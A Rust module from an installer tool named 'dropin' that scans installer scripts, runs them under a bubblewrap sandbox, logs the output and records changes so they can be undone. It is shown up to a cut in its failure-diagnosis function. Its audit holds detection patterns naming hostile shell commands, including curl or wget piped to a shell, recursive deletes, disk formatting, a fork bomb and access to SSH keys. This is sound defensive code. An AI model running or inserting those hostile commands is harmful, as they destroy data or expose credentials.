//! Installer scripts (.sh/.run/.bin): the "run anything without worrying"
//! handler.
//!
//! Safety comes in four layers, all automatic:
//!
//! 1. **Audit.** Before anything runs, readable scripts are scanned for
//!    risky patterns (deleting files, downloading code, asking for admin
//!    rights…). Every finding is explained in plain language.
//! 2. **Sandbox.** The installer runs under bubblewrap: no network unless
//!    you allow it, a read-only system, and only five folders writable
//!    (`~/.local`, `~/Applications`, `~/bin`, `~/.config`, `~/.cache`). Your SSH keys
//!    are hidden. If bubblewrap isn't installed, dropin refuses to run the
//!    script at all.
//! 3. **Undo.** Everything the installer adds, removes, or changes is
//!    recorded. Removing the app later puts everything back the way it was.
//! 4. **Logging.** Full output goes to a log file; you get a short
//!    plain-language report of what happened.

use super::{sha256_of, InstallOptions, InstallOutcome, InstallPlan};
use crate::{detect, Error, Result};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::io::{self, BufRead, IsTerminal, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, ExitStatus, Stdio};
use std::sync::{Arc, Mutex};
use std::thread;

// ---------------------------------------------------------------------------
// Audit
// ---------------------------------------------------------------------------

/// How worried should the user be about this finding?
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum Severity {
    /// Just so you know.
    Info,
    /// Worth a look before you continue.
    Warning,
    /// This could go badly. The sandbox and undo still protect you.
    Danger,
}

/// One thing the audit noticed, explained without jargon.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub severity: Severity,
    pub title: String,
    pub detail: String,
    /// True when this finding means the installer needs the internet.
    pub needs_net: bool,
}

fn finding(severity: Severity, title: &str, detail: &str) -> Finding {
    Finding {
        severity,
        title: title.into(),
        detail: detail.into(),
        needs_net: false,
    }
}

/// Scan a readable installer script for risky patterns.
/// Returns plain-language findings, most severe first.
pub fn audit(src: &Path) -> Vec<Finding> {
    let text = match read_script_text(src) {
        Some(t) => t,
        None => {
            return vec![finding(
                Severity::Info,
                "Can't preview what this installer does",
                "It's a compiled program rather than a readable script, so dropin can't \
                 list its actions in advance. It will still run fully sandboxed, everything \
                 it changes will be logged, and you can undo it all afterwards.",
            )];
        }
    };
    let lower = text.to_lowercase();
    let mut out: Vec<Finding> = Vec::new();

    if text.trim().is_empty() {
        out.push(finding(
            Severity::Warning,
            "This file is empty",
            "There is nothing to run. The download may have failed or the file may be a \
             placeholder. Re-download it before installing.",
        ));
        return out;
    }

    // --- Danger -----------------------------------------------------------
    if has_rm_rf(&lower) {
        out.push(finding(
            Severity::Danger,
            "Tries to delete files",
            "The script contains a recursive delete command. If it has a bug or a variable \
             is empty, it could wipe the wrong folder. The sandbox limits any damage to your \
             install folders, and undo can bring deleted files back.",
        ));
    }
    let pipes_to_shell = ["| sh", "|sh", "| bash", "|bash"]
        .iter()
        .any(|p| lower.contains(p));
    if (lower.contains("curl") || lower.contains("wget")) && pipes_to_shell {
        out.push(finding(
            Severity::Danger,
            "Downloads and runs code from the internet",
            "The script fetches something online and executes it immediately — the most \
             common way malicious software gets in. Only continue if you fully trust the source.",
        ));
    }
    if lower.contains("mkfs.") || lower.contains("mkfs ") {
        out.push(finding(
            Severity::Danger,
            "Tries to format a disk",
            "The script contains a disk-formatting command, which destroys everything on \
             a drive. The sandbox blocks access to disks, so this will fail safely.",
        ));
    }
    if lower.contains("of=/dev/") {
        out.push(finding(
            Severity::Danger,
            "Writes directly to a device",
            "The script writes raw data to a disk or device, which can destroy data. The \
             sandbox blocks device access, so this will fail safely.",
        ));
    }
    if lower.contains(":(){ :|:& };:") {
        out.push(finding(
            Severity::Danger,
            "Tries to crash your computer",
            "The script contains a 'fork bomb' that multiplies processes until the system \
             locks up. The sandbox contains it.",
        ));
    }
    if lower.contains("chmod") && (lower.contains("+s") || lower.contains("u+s")) {
        out.push(finding(
            Severity::Danger,
            "Gives a program extra privileges",
            "The script marks a program to run with elevated privileges. The sandbox \
             prevents this from taking effect outside the sandbox.",
        ));
    }

    // --- Warning ----------------------------------------------------------
    if lower.contains("sudo ") || lower.contains("\nsudo") {
        out.push(finding(
            Severity::Warning,
            "Asks for administrator access",
            "The script tries to use sudo. Dropin installs never need administrator \
             rights, and the sandbox has none to give — this step will fail.",
        ));
    }
    if has_system_path(&lower) {
        out.push(finding(
            Severity::Warning,
            "Tries to change system folders",
            "The script touches folders outside your home directory. Dropin keeps the \
             whole system read-only, so those steps will fail — the install may be incomplete.",
        ));
    }
    if lower.contains("crontab")
        || lower.contains("systemctl enable")
        || lower.contains(".config/autostart")
    {
        out.push(finding(
            Severity::Warning,
            "Sets itself to start automatically",
            "The script arranges to run in the background or at login. You'll see exactly \
             what it added in the report, and removing the app cleans it up.",
        ));
    }
    if lower.contains(".ssh")
        || lower.contains(".gnupg")
        || lower.contains("id_rsa")
        || lower.contains(".pem\"")
    {
        out.push(finding(
            Severity::Warning,
            "Looks at private keys",
            "The script references SSH or encryption keys. Dropin hides your real keys \
             from installers, so there's nothing for it to find.",
        ));
    }

    // --- Info -------------------------------------------------------------
    let mut net = finding(
        Severity::Info,
        "Downloads extra files from the internet",
        "The installer fetches additional files while it runs, so it needs internet \
         access. Dropin blocks the internet by default — you can allow it just for this install.",
    );
    net.needs_net = true;
    if (lower.contains("curl ")
        || lower.contains("\ncurl")
        || lower.contains("wget ")
        || lower.contains("\nwget"))
        && !out
            .iter()
            .any(|f| f.title.contains("Downloads and runs code"))
    {
        out.push(net);
    }
    if lower.contains("makeself") {
        out.push(finding(
            Severity::Info,
            "Self-extracting installer",
            "This is a standard self-extracting package: it unpacks files and then runs \
             its own setup steps.",
        ));
    }

    if out.is_empty() {
        out.push(finding(
            Severity::Info,
            "Nothing unusual found",
            "The script doesn't do anything on dropin's risk list. It still runs \
             sandboxed, and everything it changes is logged and reversible.",
        ));
    }

    // Most severe first.
    out.sort_by_key(|f| match f.severity {
        Severity::Danger => 0,
        Severity::Warning => 1,
        Severity::Info => 2,
    });
    out
}

/// Read the first 256 KiB as text if it looks like a script.
fn read_script_text(src: &Path) -> Option<String> {
    let data = std::fs::read(src).ok()?;
    let head = &data[..data.len().min(256 * 1024)];
    // Binary if it contains NUL bytes.
    if head.contains(&0) {
        // Makeself .run files are shell scripts with a binary payload
        // appended — the head is still readable text.
        let text_head = head.iter().take_while(|&&b| b != 0).collect::<Vec<_>>();
        if text_head.len() < 200 {
            return None;
        }
        return String::from_utf8(text_head.into_iter().copied().collect()).ok();
    }
    String::from_utf8(head.to_vec()).ok()
}

/// Any recursive force-delete: always worth flagging, since an empty
/// variable (`rm -rf "$DIR/"`) turns it into a disaster.
fn has_rm_rf(lower: &str) -> bool {
    lower.lines().any(|line| {
        let line = line.trim();
        (line.contains("rm ") || line.starts_with("rm"))
            && (line.contains("-rf") || line.contains("-fr") || line.contains("--recursive"))
    })
}

/// System paths (/etc/, /usr/…) as real path starts — not `.local/bin/`
/// or `$HOME/...` which merely contain those substrings.
fn has_system_path(lower: &str) -> bool {
    const PREFIXES: [&str; 5] = ["/etc/", "/usr/", "/opt/", "/bin/", "/sbin/"];
    // Boundaries that can precede a real absolute path.
    const BOUNDARIES: [&str; 6] = [" ", "\"", "'", "=", ":", "\t"];
    lower.lines().any(|line| {
        let trimmed = line.trim_start();
        PREFIXES.iter().any(|p| {
            BOUNDARIES.iter().any(|b| line.contains(&format!("{b}{p}"))) || trimmed.starts_with(p)
        })
    })
}

pub fn plan(src: &Path) -> Result<InstallPlan> {
    let d = detect::detect(src)?;
    let mut steps = vec![
        "You confirm, then the vendor's installer runs sandboxed".into(),
        "Everything it changes is logged and fully reversible".into(),
        "dropin records it as an external install".into(),
    ];
    // Surface the static audit in `dropin info` too, not just at install
    // time, so the dry run actually tells you what the script does.
    for f in audit(src) {
        let tag = match f.severity {
            Severity::Info => "note",
            Severity::Warning => "warning",
            Severity::Danger => "DANGER",
        };
        steps.push(format!("[{tag}] {}", f.title));
    }
    Ok(InstallPlan {
        app_name: d.name_hint.clone(),
        version: None,
        steps,
        needs_root: false,
        needs_confirmation: true,
    })
}

// ---------------------------------------------------------------------------
// Sandbox
// ---------------------------------------------------------------------------

/// Folders an installer is allowed to write to. Everything else in $HOME
/// is read-only; your SSH keys are hidden entirely.
fn writable_roots() -> Vec<PathBuf> {
    let home = crate::home_dir();
    let mut roots = Vec::new();
    for rel in [
        "./.local",
        "./Applications",
        "./bin",
        "./.config",
        "./.cache",
    ] {
        let p = home.join(rel.trim_start_matches("./"));
        let _ = std::fs::create_dir_all(&p);
        roots.push(p);
    }
    roots
}

/// Check that bwrap can actually create a sandbox here.
pub(crate) fn bwrap_probe() -> std::result::Result<(), String> {
    let out = Command::new("bwrap")
        .args([
            "--ro-bind",
            "/",
            "/",
            "--unshare-user",
            "--unshare-pid",
            "--die-with-parent",
            "true",
        ])
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .output()
        .map_err(|e| format!("couldn't run bwrap: {e}"))?;
    if out.status.success() {
        Ok(())
    } else {
        let err = String::from_utf8_lossy(&out.stderr);
        Err(err
            .trim()
            .lines()
            .next()
            .unwrap_or("bwrap failed")
            .to_string())
    }
}

/// One writable root staged through an overlayfs upper layer.
struct OverlayRoot {
    real: PathBuf,
    upper: PathBuf,
    work: PathBuf,
}

/// Is overlayfs usable in an unprivileged bwrap sandbox here?
fn overlay_supported() -> bool {
    static SUPPORTED: std::sync::OnceLock<bool> = std::sync::OnceLock::new();
    *SUPPORTED.get_or_init(|| {
        let d = crate::unique_temp_dir("dropin-overlay-probe");
        let lower = d.join("lower");
        let upper = d.join("upper");
        let work = d.join("work");
        if std::fs::create_dir_all(&lower).is_err()
            || std::fs::create_dir_all(&upper).is_err()
            || std::fs::create_dir_all(&work).is_err()
        {
            let _ = std::fs::remove_dir_all(&d);
            return false;
        }
        let ok = Command::new("bwrap")
            .args(["--ro-bind", "/", "/", "--overlay-src"])
            .arg(&lower)
            .arg("--overlay")
            .arg(&upper)
            .arg(&work)
            .arg(&lower)
            .args(["--", "true"])
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        let _ = std::fs::remove_dir_all(&d);
        ok
    })
}

/// Create overlay upper/work dirs for each writable root. The staging dirs
/// live under /tmp, outside every writable root, so the overlay isn't
/// recursively nested inside its own lower layer.
fn make_overlays(slug: &str) -> Result<Vec<OverlayRoot>> {
    let base = crate::unique_temp_dir(&format!("dropin-overlay-{slug}"));
    let mut out = Vec::new();
    for (i, real) in writable_roots().into_iter().enumerate() {
        let upper = base.join(format!("{i}/upper"));
        let work = base.join(format!("{i}/work"));
        std::fs::create_dir_all(&upper)?;
        std::fs::create_dir_all(&work)?;
        out.push(OverlayRoot { real, upper, work });
    }
    Ok(out)
}

/// Copy the overlay upper layers into the real roots.
///
/// Overlayfs represents a deletion as a character device with rdev 0/0
/// (a "whiteout"). We remove the corresponding real path for those, and
/// copy new/modified files, symlinks, and directories.
fn apply_overlays(overlays: &[OverlayRoot]) -> Result<()> {
    for ov in overlays {
        if !ov.upper.exists() {
            continue;
        }
        for entry in walkdir::WalkDir::new(&ov.upper)
            .into_iter()
            .filter_map(|e| e.ok())
        {
            let rel = match entry.path().strip_prefix(&ov.upper) {
                Ok(r) if !r.as_os_str().is_empty() => r,
                _ => continue,
            };
            let dest = ov.real.join(rel);
            let ft = entry.file_type();
            if ft.is_dir() {
                std::fs::create_dir_all(&dest)?;
                continue;
            }
            if let Some(parent) = dest.parent() {
                std::fs::create_dir_all(parent)?;
            }
            if ft.is_symlink() {
                let target = std::fs::read_link(entry.path())?;
                let _ = std::fs::remove_file(&dest);
                std::os::unix::fs::symlink(target, &dest)?;
                continue;
            }
            if ft.is_file() {
                // Write to a temp file and rename over the destination. A
                // direct copy would edit the existing inode in place, which
                // also changes the hardlink backup and defeats undo.
                let name = dest
                    .file_name()
                    .map(|n| n.to_string_lossy().into_owned())
                    .unwrap_or_else(|| "file".into());
                let tmp =
                    dest.with_file_name(format!(".{name}.dropin-apply-{}", std::process::id()));
                std::fs::copy(entry.path(), &tmp)?;
                if let Ok(meta) = entry.metadata() {
                    let _ = std::fs::set_permissions(&tmp, meta.permissions());
                }
                std::fs::rename(&tmp, &dest)?;
                continue;
            }
            // Whiteout: a char device with rdev 0/0 means "deleted".
            #[cfg(unix)]
            {
                use std::os::unix::fs::FileTypeExt;
                if ft.is_char_device() {
                    if let Ok(meta) = entry.metadata() {
                        use std::os::unix::fs::MetadataExt;
                        if meta.rdev() == 0 {
                            let _ = crate::ledger::remove_path(&dest);
                            continue;
                        }
                    }
                }
            }
            eprintln!(
                "warning: skipping unsupported overlay entry {}",
                entry.path().display()
            );
        }
    }
    Ok(())
}

/// Warn about changes that reach outside the app's own name: startup
/// entries, overwritten commands, and other apps' menu entries. This is a
/// heuristic, not a block; the undo record still covers everything.
fn warn_suspicious(overlays: &[OverlayRoot], slug: &str) {
    let mut warnings = Vec::new();
    for ov in overlays {
        for entry in walkdir::WalkDir::new(&ov.upper)
            .into_iter()
            .filter_map(|e| e.ok())
        {
            let rel = match entry.path().strip_prefix(&ov.upper) {
                Ok(r) if !r.as_os_str().is_empty() => r,
                _ => continue,
            };
            let dest = ov.real.join(rel);
            let s = dest.to_string_lossy();
            if s.contains("/.config/autostart/") || s.contains("/.config/systemd/user/") {
                warnings.push(format!("adds a startup entry: {}", dest.display()));
            } else if s.contains("/.local/bin/") && dest.exists() {
                warnings.push(format!(
                    "overwrites an existing command: {}",
                    dest.display()
                ));
            } else if s.contains("/.local/share/applications/") && !s.contains(slug) {
                warnings.push(format!(
                    "adds or changes another app's menu entry: {}",
                    dest.display()
                ));
            }
        }
    }
    if !warnings.is_empty() {
        eprintln!("note: the installer touched files outside its own name:");
        for w in warnings.iter().take(10) {
            eprintln!("  - {w}");
        }
        if warnings.len() > 10 {
            eprintln!("  ... and {} more", warnings.len() - 10);
        }
    }
}

/// Remove the overlay staging dirs.
fn cleanup_overlays(overlays: &[OverlayRoot]) {
    if let Some(first) = overlays.first() {
        if let Some(base) = first.upper.parent().and_then(|p| p.parent()) {
            let _ = std::fs::remove_dir_all(base);
        }
    }
}

/// Build the bubblewrap command for a vendor installer.
///
/// Writable roots are staged through overlayfs when the kernel supports it:
/// the installer sees the real files but writes go to a temporary upper
/// layer, which is applied to the real roots only after the run. This keeps
/// a malicious installer from directly modifying unrelated configs.
fn sandbox_command(src: &Path, allow_net: bool, slug: &str) -> Result<(Command, Vec<OverlayRoot>)> {
    if !crate::have("bwrap") {
        return Err(Error::Refused(
            "bwrap (bubblewrap) is required to run installer scripts safely, but it isn't installed.\n\
             Install it for your distro (e.g. `apt install bubblewrap`) and try again."
                .into(),
        ));
    }
    // A bwrap binary can exist while user namespaces are disabled (common on
    // hardened kernels). Probe once so the user gets a clear explanation
    // instead of a cryptic failure mid-install.
    if let Err(why) = bwrap_probe() {
        return Err(Error::Refused(format!(
            "bubblewrap is installed but can't create a sandbox on this system.\n\
             This usually means unprivileged user namespaces are disabled.\n\
             Details: {why}\n\
             Enable them (e.g. `sysctl kernel.unprivileged_userns_clone=1`) or install \
             the installer manually if you trust it."
        )));
    }
    let home = crate::home_dir();
    let home_s = home.to_string_lossy().to_string();
    let is_sh = src.extension().map(|e| e == "sh").unwrap_or(false);
    if !is_sh {
        use std::os::unix::fs::PermissionsExt;
        let mut perms = std::fs::metadata(src)?.permissions();
        perms.set_mode(perms.mode() | 0o755);
        std::fs::set_permissions(src, perms)?;
    }

    let mut cmd = Command::new("bwrap");
    // Namespaces: everything unshared; network only when allowed.
    cmd.args([
        "--unshare-user",
        "--unshare-ipc",
        "--unshare-pid",
        "--unshare-uts",
        "--unshare-cgroup",
    ]);
    if !allow_net {
        cmd.arg("--unshare-net");
    }
    cmd.args(["--die-with-parent", "--new-session"]);
    // Base system, read-only.
    cmd.args(["--ro-bind", "/usr", "/usr"]);
    // /bin, /lib, etc: on usr-merged distros these are symlinks into /usr;
    // on older distros they're real directories. Mirror the host: symlink
    // where the host symlinks, bind where the host has real dirs.
    for link in ["/bin", "/lib", "/lib64", "/sbin", "/lib32"] {
        let host = std::path::Path::new(link);
        if host.is_symlink() {
            if let Ok(target) = std::fs::read_link(host) {
                if let Some(t) = target.to_str() {
                    cmd.args(["--symlink", t, link]);
                    continue;
                }
            }
        }
        if host.is_dir() {
            if let Some(h) = host.to_str() {
                cmd.args(["--ro-bind", h, h]);
            }
        }
        // If it doesn't exist on the host (e.g. /lib32), skip it.
    }
    cmd.args(["--ro-bind", "/etc", "/etc"]);
    // Fresh /tmp, /proc and /dev first. Anything bound later (including a
    // HOME or installer that happens to live under /tmp) must come after
    // this, because later mounts win.
    cmd.args(["--tmpfs", "/tmp", "--proc", "/proc", "--dev", "/dev"]);
    // HOME read-only, then stage the install folders.
    cmd.args(["--ro-bind", &home_s, &home_s]);
    let mut overlays = Vec::new();
    if overlay_supported() {
        overlays = make_overlays(slug)?;
        for ov in &overlays {
            cmd.args(["--overlay-src", &ov.real.to_string_lossy()]);
            cmd.args([
                "--overlay",
                &ov.upper.to_string_lossy(),
                &ov.work.to_string_lossy(),
                &ov.real.to_string_lossy(),
            ]);
        }
    } else {
        // Fallback: direct writable binds (the old behavior). The undo
        // snapshot still records every change.
        eprintln!(
            "note: overlayfs isn't available here; installer writes go directly to your folders"
        );
        for root in writable_roots() {
            let s = root.to_string_lossy().to_string();
            cmd.args(["--bind", &s, &s]);
        }
    }
    // Hide secrets even from reading. (After the binds: later mounts win.)
    // Only mount over paths that actually exist: bwrap cannot create a
    // mountpoint inside the read-only HOME bind, so a missing ~/.ssh would
    // abort the whole sandbox.
    for secret in [".ssh", ".gnupg"] {
        let p = home.join(secret);
        if p.is_dir() {
            cmd.args(["--tmpfs", &p.to_string_lossy()]);
        }
    }
    // The installer file itself must be visible inside the sandbox. Bind it
    // after the /tmp tmpfs so a script that lives under /tmp is not hidden.
    if let Some(src_s) = src.to_str() {
        cmd.args(["--ro-bind", src_s, src_s]);
    }
    if is_sh {
        cmd.arg("sh").arg(src);
    } else {
        cmd.arg(src);
    }
    // The sandbox's HOME must match the directory we bound, otherwise an
    // installer writing to $HOME lands in the ephemeral sandbox root and its
    // files vanish when the sandbox exits.
    cmd.env("HOME", &home_s);
    Ok((cmd, overlays))
}

// ---------------------------------------------------------------------------
// Logging
// ---------------------------------------------------------------------------

fn log_dir() -> PathBuf {
    let d = crate::home_dir().join(".local/share/dropin/script-logs");
    let _ = std::fs::create_dir_all(&d);
    d
}

/// Callback for live installer output lines.
type LineCallback = Box<dyn FnMut(&str) + Send>;
/// Shared log file + live callback for the output pump threads.
type SharedLog = Arc<Mutex<(std::fs::File, Option<LineCallback>)>>;

/// Run `cmd`, streaming stdout/stderr to a log file (and to `on_line`).
/// Returns the exit status. `tag` names the log file.
fn run_and_log(
    cmd: &mut Command,
    tag: &str,
    on_line: Option<LineCallback>,
) -> Result<(ExitStatus, PathBuf)> {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let log_path = log_dir().join(format!("{tag}-{nanos}.log"));
    let file = std::fs::File::create(&log_path)?;
    let shared: SharedLog = Arc::new(Mutex::new((file, on_line)));

    let mut child = cmd
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| Error::Command(format!("starting sandboxed installer: {e}")))?;

    // Stdout and stderr both get pumped; types differ so handle separately.
    let stdout = child.stdout.take();
    let stderr = child.stderr.take();
    let t1 = stdout.map(|p| {
        let shared = Arc::clone(&shared);
        thread::spawn(move || {
            let reader = io::BufReader::new(p);
            for line in reader.lines().map_while(|l| l.ok()) {
                if let Ok(mut guard) = shared.lock() {
                    let _ = writeln!(guard.0, "{line}");
                    if let Some(cb) = guard.1.as_mut() {
                        cb(&line);
                    }
                }
            }
        })
    });
    let t2 = stderr.map(|p| {
        let shared = Arc::clone(&shared);
        thread::spawn(move || {
            let reader = io::BufReader::new(p);
            for line in reader.lines().map_while(|l| l.ok()) {
                if let Ok(mut guard) = shared.lock() {
                    let _ = writeln!(guard.0, "{line}");
                    if let Some(cb) = guard.1.as_mut() {
                        cb(&line);
                    }
                }
            }
        })
    });
    let status = child
        .wait()
        .map_err(|e| Error::Command(format!("waiting for installer: {e}")))?;
    if let Some(t) = t1 {
        let _ = t.join();
    }
    if let Some(t) = t2 {
        let _ = t.join();
    }
    // Keep only the 5 newest logs per tag.
    prune_logs(tag);
    Ok((status, log_path))
}

fn prune_logs(tag: &str) {
    let mut logs: Vec<_> = std::fs::read_dir(log_dir())
        .into_iter()
        .flatten()
        .filter_map(|e| e.ok())
        .map(|e| e.path())
        .filter(|p| {
            p.file_name()
                .and_then(|n| n.to_str())
                .map(|n| n.starts_with(tag) && n.ends_with(".log"))
                .unwrap_or(false)
        })
        .collect();
    logs.sort();
    while logs.len() > 5 {
        std::fs::remove_file(logs.remove(0)).ok();
    }
}

// ---------------------------------------------------------------------------
// Snapshots, backup, undo
// ---------------------------------------------------------------------------

/// path -> (size, mtime_nanos). Symlinks tracked by presence.
/// Nanosecond mtime: second granularity misses same-second edits.
/// Per-file fingerprint: (size, mtime in ns, inode). The inode catches an
/// atomic replace (write temp + rename) even when the new file has the same
/// size and the filesystem's timestamp tick hasn't advanced.
type FileMap = BTreeMap<PathBuf, (u64, i128, u64)>;

fn mtime_nanos(m: &std::fs::Metadata) -> i128 {
    m.modified()
        .ok()
        .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
        .map(|d| d.as_nanos() as i128)
        .unwrap_or(0)
}

/// Snapshot every file in the writable install folders.
fn snapshot_writable() -> FileMap {
    let mut map = FileMap::new();
    // dropin's own state (ledger, logs, undo records, backups) is not part of
    // the installer's footprint. Excluding it keeps undo from deleting the
    // very log/record it is about to use.
    let own_state = [
        crate::home_dir().join(".local/share/dropin"),
        crate::home_dir().join(".cache/dropin"),
    ];
    for root in writable_roots() {
        for entry in walkdir::WalkDir::new(&root)
            .into_iter()
            .filter_map(|e| e.ok())
            .take(200_000)
        {
            let p = entry.path().to_path_buf();
            if own_state.iter().any(|s| p.starts_with(s)) {
                continue;
            }
            let ft = entry.file_type();
            if ft.is_file() {
                if let Ok(m) = entry.metadata() {
                    use std::os::unix::fs::MetadataExt;
                    map.insert(p, (m.len(), mtime_nanos(&m), m.ino()));
                }
            } else if ft.is_symlink() {
                map.insert(p, (0, 0, 0));
            }
        }
    }
    map
}

fn backup_root() -> PathBuf {
    let d = crate::home_dir().join(".cache/dropin/script-backup");
    let _ = std::fs::create_dir_all(&d);
    d
}

fn undo_path(slug: &str) -> PathBuf {
    let d = crate::home_dir().join(".local/share/dropin/undo");
    let _ = std::fs::create_dir_all(&d);
    d.join(format!("{slug}.json"))
}

/// Hardlink every snapshotted file into `dest` (same names, relative to $HOME).
/// Hardlinks are instant and share disk space until the installer changes them.
///
/// Limitation: protects against deleted and atomically-replaced files (the
/// rename breaks the hardlink, keeping our copy). It does NOT protect against
/// in-place byte edits through the original path — those change the backup's
/// copy too. Installers overwhelmingly use atomic replace, so this covers
/// the realistic cases.
fn hardlink_snapshot(map: &FileMap, dest: &Path) -> Result<()> {
    let home = crate::home_dir();
    for path in map.keys() {
        let rel = match path.strip_prefix(&home) {
            Ok(r) => r,
            Err(_) => continue,
        };
        let target = dest.join(rel);
        if let Some(parent) = target.parent() {
            std::fs::create_dir_all(parent)?;
        }
        if std::fs::hard_link(path, &target).is_err() {
            // Cross-device or odd file: fall back to a copy.
            std::fs::copy(path, &target).ok();
        }
    }
    Ok(())
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Diff {
    pub added: Vec<PathBuf>,
    pub removed: Vec<PathBuf>,
    pub modified: Vec<PathBuf>,
}

fn diff_maps(before: &FileMap, after: &FileMap) -> Diff {
    let mut d = Diff::default();
    for (p, meta) in after {
        match before.get(p) {
            None => d.added.push(p.clone()),
            Some(old) if old != meta => d.modified.push(p.clone()),
            _ => {}
        }
    }
    for p in before.keys() {
        if !after.contains_key(p) {
            d.removed.push(p.clone());
        }
    }
    d.added.sort();
    d.removed.sort();
    d.modified.sort();
    d
}

/// Everything needed to undo a script install, and to explain it.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScriptReport {
    pub success: bool,
    pub added: Vec<PathBuf>,
    pub removed: Vec<PathBuf>,
    pub modified: Vec<PathBuf>,
    pub log_path: PathBuf,
    pub failure_hint: Option<String>,
    /// Was the internet allowed for this run?
    pub net_allowed: bool,
}

fn write_undo_record(slug: &str, report: &ScriptReport, backup_dir: &Path) -> Result<()> {
    #[derive(Serialize)]
    struct Record<'a> {
        backup_dir: &'a Path,
        report: &'a ScriptReport,
    }
    let json = serde_json::to_string_pretty(&Record { backup_dir, report })
        .map_err(|e| Error::Unsupported(format!("serializing undo record: {e}")))?;
    std::fs::write(undo_path(slug), json)?;
    Ok(())
}

/// Read the undo record for a script install, if one exists.
pub fn read_report(slug: &str) -> Option<ScriptReport> {
    #[derive(Deserialize)]
    struct Record {
        report: ScriptReport,
    }
    std::fs::read_to_string(undo_path(slug))
        .ok()
        .and_then(|t| serde_json::from_str::<Record>(&t).ok())
        .map(|r| r.report)
}

/// Undo everything a script installer did: delete what it added, bring back
/// what it deleted, restore what it changed. Returns a plain-language summary.
pub fn undo_install(slug: &str) -> Result<String> {
    #[derive(Deserialize)]
    struct Record {
        backup_dir: PathBuf,
        report: ScriptReport,
    }
    let text = std::fs::read_to_string(undo_path(slug))
        .map_err(|_| Error::NotInstalled(format!("no undo record for {slug}")))?;
    let rec: Record = serde_json::from_str(&text)
        .map_err(|e| Error::Unsupported(format!("bad undo record: {e}")))?;
    let home = crate::home_dir();
    let mut restored = 0;

    // Bring back deleted files from the hardlink backup.
    for p in &rec.report.removed {
        let rel = match p.strip_prefix(&home) {
            Ok(r) => r,
            Err(_) => continue,
        };
        let src = rec.backup_dir.join(rel);
        if src.exists() {
            if let Some(parent) = p.parent() {
                std::fs::create_dir_all(parent).ok();
            }
            // Rename breaks the hardlink (keeps our copy intact); fall back to copy.
            if std::fs::rename(&src, p).is_err() {
                std::fs::copy(&src, p).ok();
            }
            restored += 1;
        }
    }
    // Restore modified files from backup (best effort: in-place edits made
    // through the original path also changed the backup's copy).
    for p in &rec.report.modified {
        let rel = match p.strip_prefix(&home) {
            Ok(r) => r,
            Err(_) => continue,
        };
        let src = rec.backup_dir.join(rel);
        if src.exists() {
            std::fs::copy(&src, p).ok();
            restored += 1;
        }
    }
    // Remove what the installer added.
    let mut removed = 0;
    let mut added_sorted = rec.report.added.clone();
    added_sorted.sort_by_key(|p| std::cmp::Reverse(p.components().count()));
    for p in &added_sorted {
        if crate::ledger::remove_path(p).is_ok() {
            removed += 1;
            remove_empty_parents(p, &home);
        }
    }
    std::fs::remove_dir_all(&rec.backup_dir).ok();
    std::fs::remove_file(undo_path(slug)).ok();

    let mut parts = vec![format!(
        "Undid the install: removed {removed} added file(s)"
    )];
    if restored > 0 {
        parts.push(format!(
            "brought back {restored} file(s) it had changed or deleted"
        ));
    }
    Ok(parts.join(", ") + ".")
}

/// Remove now-empty parent directories of a deleted file, stopping at the
/// writable roots so we never delete `~/.local`, `~/.config`, etc.
fn remove_empty_parents(path: &Path, home: &Path) {
    let stop = [
        home.join(".local"),
        home.join(".config"),
        home.join(".cache"),
        home.join("Applications"),
        home.join("bin"),
    ];
    let mut cur = path.parent();
    while let Some(dir) = cur {
        if dir == home || stop.contains(&dir.to_path_buf()) || !dir.starts_with(home) {
            break;
        }
        if std::fs::remove_dir(dir).is_err() {
            break; // not empty (or not ours)
        }
        cur = dir.parent();
    }
}

// ---------------------------------------------------------------------------
// Plain-language reporting
// ---------------------------------------------------------------------------

/// Explain a finished script install without jargon.
pub fn describe_report(app: &str, r: &ScriptReport) -> String {
    // Empty when the GUI couldn't recover the name; fall back gracefully.
    let title = if app.is_empty() {
        "The installer".to_string()
    } else {
        format!("“{app}”")
    };
    let mut lines: Vec<String> = Vec::new();
    if r.success {
        lines.push(format!("{title} installed successfully."));
        if !r.added.is_empty() {
            lines.push(format!(
                "It added {} new file{} to your install folders.",
                r.added.len(),
                if r.added.len() == 1 { "" } else { "s" }
            ));
        }
        let menu = r.added.iter().any(|p| {
            p.to_string_lossy().contains(".local/share/applications")
                && p.extension().and_then(|e| e.to_str()) == Some("desktop")
        });
        if menu {
            lines.push("You'll find it in your app menu.".into());
        } else if r.added.iter().any(|p| {
            let s = p.to_string_lossy();
            s.contains(".local/bin")
                || s.contains("/bin/")
                || p.extension().map(|e| e == "AppImage").unwrap_or(false)
        }) {
            lines.push(
                "It didn't add a menu entry — look for its program files in ~/.local/bin.".into(),
            );
        }
        if !r.removed.is_empty() || !r.modified.is_empty() {
            lines.push(format!(
                "It also changed {} existing file{} — removing {title} will put everything back.",
                r.removed.len() + r.modified.len(),
                if r.removed.len() + r.modified.len() == 1 {
                    ""
                } else {
                    "s"
                }
            ));
        }
    } else {
        lines.push(format!("{title} didn't finish installing."));
        if let Some(hint) = &r.failure_hint {
            lines.push(hint.clone());
        } else {
            lines.push("The full log below has the technical details.".into());
        }
        if !r.net_allowed {
            lines.push(
                "Tip: if it needed to download files, try again with internet access allowed."
                    .into(),
            );
        }
    }
    lines.join("\n")
}

/// Guess what went wrong from the log, in plain language.
fn diagnose_failure(log_text: &str, net_allowed: bool) -> Option<String> {
    let lower = log_text.to_lowercase();
    if !net_allowed
        && (lower.contains("could not resolve host")
            || lower.contains("network is unreachable")
            || lower.contains("temporary failure in name resolution")
            || lower.contains("failed to connect"))
    {
        return Some(
            "It tried to reach the internet, which was blocked. Run it again and allow internet access.".into(),
        );
    }
